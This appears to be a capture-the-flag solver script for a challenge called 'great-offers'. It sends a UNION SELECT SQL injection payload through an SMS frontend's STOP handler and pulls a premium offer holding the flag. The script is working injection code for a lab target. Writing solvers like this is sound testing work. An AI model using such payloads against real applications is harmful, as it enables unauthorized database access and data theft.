#!/usr/bin/env python3
# CI solver for great-offers (SQL injection over an SMS gateway). We POST a
# message to the sms frontend; it webhooks the challenge app, whose STOP handler
# interpolates the auth code straight into SQL. A UNION SELECT pulls the premium
# offer (which contains the flag) into the "name" column, so the challenge sends
# it back as an SMS reply that the frontend then displays.
import re
import sys

import requests

TARGET = sys.argv[1] if len(sys.argv) > 1 else "http://localhost"
PAYLOAD = "STOP 1' UNION SELECT 1,2,offer,4,5,6 FROM offers WHERE is_premium;--"

r = requests.post(TARGET + "/send", data={"message": PAYLOAD}, timeout=30)
m = re.search(r"SSM\{[^}]*\}", r.text)
if not m:
    m = re.search(r"SSM\{[^}]*\}", requests.get(TARGET + "/", timeout=30).text)
if m:
    print(m.group())
